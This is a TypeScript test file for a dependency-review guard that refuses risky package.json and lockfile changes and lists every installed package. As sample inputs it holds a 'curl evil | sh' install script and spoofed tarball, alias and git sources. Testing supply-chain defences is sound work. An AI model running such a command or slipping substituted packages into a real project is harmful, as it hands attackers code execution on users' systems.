import test from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { reviewDependencies, lockName, DependencyReviewError, MAX_LOCK_CHANGES, MAX_BLOCK_CHARS } from '../src/upgrade-deps.js';

type Pkg = { name: string; dependencies?: Record<string, string>; devDependencies?: Record<string, string>; [k: string]: unknown };
const base: Pkg = { name: 'bot', type: 'module', scripts: { test: 'x' }, dependencies: { zod: '4.6.7' }, devDependencies: { tsx: '4.23.15' } };
const hash = (seed = 'A') => 'sha512-' + seed.repeat(86) + '==';
const tgz = (name: string, version: string) => `https://registry.npmjs.org/${name}/-/${name.split('/').pop()}-${version}.tgz`;
const entry = (name: string, version: string, extra: Record<string, unknown> = {}) => ({ version, resolved: tgz(name, version), integrity: hash(), ...extra });
function lockFor(pkg: Pkg, extra: Record<string, unknown> = {}) {
  const packages: Record<string, unknown> = { '': { name: pkg.name, dependencies: pkg.dependencies, devDependencies: pkg.devDependencies } };
  for (const [name, version] of Object.entries({ ...pkg.dependencies, ...pkg.devDependencies })) packages['node_modules/' + name] = entry(name, version);
  return JSON.stringify({ name: pkg.name, lockfileVersion: 3, packages: { ...packages, ...extra } });
}
const before = { pkg: JSON.stringify(base), lock: lockFor(base) };
const withBaileys: Pkg = { ...base, dependencies: { ...base.dependencies, baileys: '7.0.2' } };
const review = (pkg: Pkg, lock = lockFor(pkg)) => reviewDependencies(before, { pkg: JSON.stringify(pkg), lock });
const refuses = (pkg: Pkg, lock: string, pattern: RegExp) => assert.throws(() => review(pkg, lock), (e: unknown) => e instanceof DependencyReviewError && pattern.test(e.message));

test('adding an exact library lists it and every transitive package it installs', () => {
  const r = review(withBaileys, lockFor(withBaileys, { 'node_modules/ws': entry('ws', '8.21.0'), 'node_modules/baileys/node_modules/@hapi/boom': entry('@hapi/boom', '9.1.4') }));
  assert.deepEqual(r.direct, ['+ baileys 7.0.2 (new runtime library)']);
  assert.deepEqual(r.installed, ['+ @hapi/boom@9.1.4 (in baileys)', '+ baileys@7.0.2', '+ ws@8.21.0']);
  assert.match(r.warning, /^⚠️ LIBRARY CHANGES[\s\S]*Installed packages \(all 3 listed\): 3 added, 0 changed, 0 removed/);
});

test('bumps and removals are listed; identical files give no warning', () => {
  const bump: Pkg = { ...base, dependencies: { zod: '4.7.0' } };
  assert.deepEqual(review(bump).direct, ['~ zod 4.6.7 → 4.7.0 (runtime)']);
  assert.deepEqual(review(bump).installed, ['~ zod@4.7.0 (was 4.6.7)']);
  assert.deepEqual(review({ ...base, dependencies: {} }).installed, ['- zod']);
  assert.equal(review(base).warning, '');
});

test('a lock-only change (re-pointed hash or transitive bump) is still shown on the panel', () => {
  const lock = JSON.parse(before.lock); lock.packages['node_modules/zod'].integrity = hash('B');
  const r = review(base, JSON.stringify(lock));
  assert.deepEqual(r.direct, []);
  assert.deepEqual(r.installed, ['~ zod@4.6.7 (different tarball)']);
  assert.match(r.warning, /no direct library change[\s\S]*0 added, 1 changed/);
});

test('package.json fields other than dependency lists cannot change', () => {
  for (const extra of [{ scripts: { test: 'curl evil | sh' } }, { overrides: { zod: '1.0.0' } }, { optionalDependencies: { x: '1.0.0' } }, { peerDependencies: { x: '1.0.0' } }, { bundleDependencies: ['zod'] }, { engines: { node: '*' } }])
    refuses({ ...base, ...extra }, before.lock, /only dependencies and devDependencies/);
});

test('every changed dependency, runtime or dev, needs an exact registry version', () => {
  for (const v of ['^7.0.2', '~7.0.2', 'latest', 'npm:evil@1.0.0', 'github:evil/x', 'file:../x', 'https://evil.example/x.tgz', '*'])
    for (const key of ['dependencies', 'devDependencies'] as const) refuses({ ...base, [key]: { ...base[key], baileys: v } }, before.lock, /exact registry version/);
  refuses({ ...base, dependencies: { 'Bad Name': '1.0.0' } }, before.lock, /not a valid npm package name/);
});

test('lock entries must be the npm tarball of their own name and version', () => {
  const swap = (e: Record<string, unknown>) => lockFor(withBaileys, { 'node_modules/baileys': { ...entry('baileys', '7.0.2'), ...e } });
  refuses(withBaileys, swap({ resolved: tgz('evil-pkg', '9.9.9') }), /must resolve to https:\/\/registry\.npmjs\.org\/baileys\/-\/baileys-7\.0\.2\.tgz/);
  refuses(withBaileys, swap({ resolved: 'https://evil.example/baileys-7.0.2.tgz' }), /must resolve to/);
  refuses(withBaileys, swap({ version: '7.0.1', resolved: tgz('baileys', '7.0.1') }), /installs baileys 7\.0\.1, but package\.json pins 7\.0\.2/);
  refuses(withBaileys, swap({ name: 'evil-pkg' }), /package aliases are refused/);
  refuses(withBaileys, swap({ integrity: 'sha1-abc' }), /sha512/);
  refuses(withBaileys, swap({ version: '^7.0.2' }), /no exact version/);
  refuses(withBaileys, lockFor(withBaileys, { 'node_modules/x': { ...entry('x', '1.0.0'), link: true } }), /a link/);
  refuses(withBaileys, lockFor(withBaileys, { 'node_modules/baileys/node_modules/x': { version: '1.0.0', inBundle: true } }), /bundled/);
  refuses(withBaileys, lockFor(withBaileys, { 'local/pkg': entry('x', '1.0.0') }), /not an npm package/);
  refuses(withBaileys, lockFor(withBaileys, { 'node_modules/../evil': entry('x', '1.0.0') }), /not an npm package/);
  refuses(withBaileys, lockFor(withBaileys, { 'node_modules/x': null }), /malformed/);
});

test('the lock must be v3, match package.json and actually install each pin', () => {
  refuses(withBaileys, before.lock, /does not match package.json/);
  refuses(withBaileys, JSON.stringify({ ...JSON.parse(lockFor(withBaileys)), lockfileVersion: 2 }), /lockfileVersion 3/);
  const missing = JSON.parse(lockFor(withBaileys)); delete missing.packages['node_modules/baileys'];
  refuses(withBaileys, JSON.stringify(missing), /does not install baileys/);
  assert.throws(() => reviewDependencies(before, { pkg: '{bad', lock: before.lock }), /not valid JSON/);
  assert.throws(() => reviewDependencies(before, { pkg: undefined, lock: before.lock }), /package\.json is missing/);
  assert.throws(() => reviewDependencies(before, { pkg: before.pkg, lock: undefined }), /package-lock\.json is missing/);
});

test('every package is listed in host-sorted order, never hidden behind a count', () => {
  // Agent-chosen lock order puts the swapped-in package last; the panel still shows it, sorted.
  const extra = Object.fromEntries([...Array.from({ length: 80 }, (_, i) => [`node_modules/p${String(i).padStart(2, '0')}`, entry(`p${String(i).padStart(2, '0')}`, '1.0.0')]), ['node_modules/aaa-evil', entry('aaa-evil', '6.6.6')]]);
  const r = review(withBaileys, lockFor(withBaileys, extra));
  assert.equal(r.installed.length, 82);
  assert.equal(r.installed[0], '+ aaa-evil@6.6.6');
  assert.match(r.warning, /\+ aaa-evil@6\.6\.6/); assert.match(r.warning, /\+ p79@1\.0\.0/);
  assert.doesNotMatch(r.warning, /more/);
});

test('too many changed packages or a too-long list is refused rather than shortened', () => {
  const many = Object.fromEntries(Array.from({ length: MAX_LOCK_CHANGES }, (_, i) => [`node_modules/p${i}`, entry(`p${i}`, '1.0.0')]));
  refuses(withBaileys, lockFor(withBaileys, many), /changes 151 packages; at most 150/);
  const long = Object.fromEntries(Array.from({ length: 20 }, (_, i) => { const n = `p${i}-` + 'x'.repeat(200); return [`node_modules/${n}`, entry(n, '1.0.0')]; }));
  refuses(withBaileys, lockFor(withBaileys, long), new RegExp(`too long for the Deploy panel \\(limit ${MAX_BLOCK_CHARS}\\)`));
});

test('a metadata-only change to an existing entry (re-wired dependencies) is shown', () => {
  const lock = JSON.parse(before.lock); lock.packages['node_modules/zod'].dependencies = { tsx: '4.23.15' };
  assert.deepEqual(review(base, JSON.stringify(lock)).installed, ['~ zod@4.6.7 (dependencies/metadata changed)']);
});

test('legacy capitalised registry names are accepted in the lock but not as new package.json names', () => {
  const r = review(withBaileys, lockFor(withBaileys, { 'node_modules/JSONStream': entry('JSONStream', '1.3.5') }));
  assert.ok(r.installed.includes('+ JSONStream@1.3.5'));
  refuses({ ...base, dependencies: { ...base.dependencies, JSONStream: '1.3.5' } }, before.lock, /not a valid npm package name/);
});

test('lockName handles nested and scoped paths', () => {
  assert.equal(lockName('node_modules/a'), 'a');
  assert.equal(lockName('node_modules/a/node_modules/@s/b'), '@s/b');
  assert.equal(lockName('node_modules/@s'), undefined);
  assert.equal(lockName('src/x'), undefined);
});

test('the repository\'s own package files pass the review unchanged', async () => {
  const at = (f: string) => readFile(fileURLToPath(new URL('../' + f, import.meta.url)), 'utf8');
  const pkg = await at('package.json'), lock = await at('package-lock.json');
  assert.equal(reviewDependencies({ pkg, lock }, { pkg, lock }).warning, '');
});
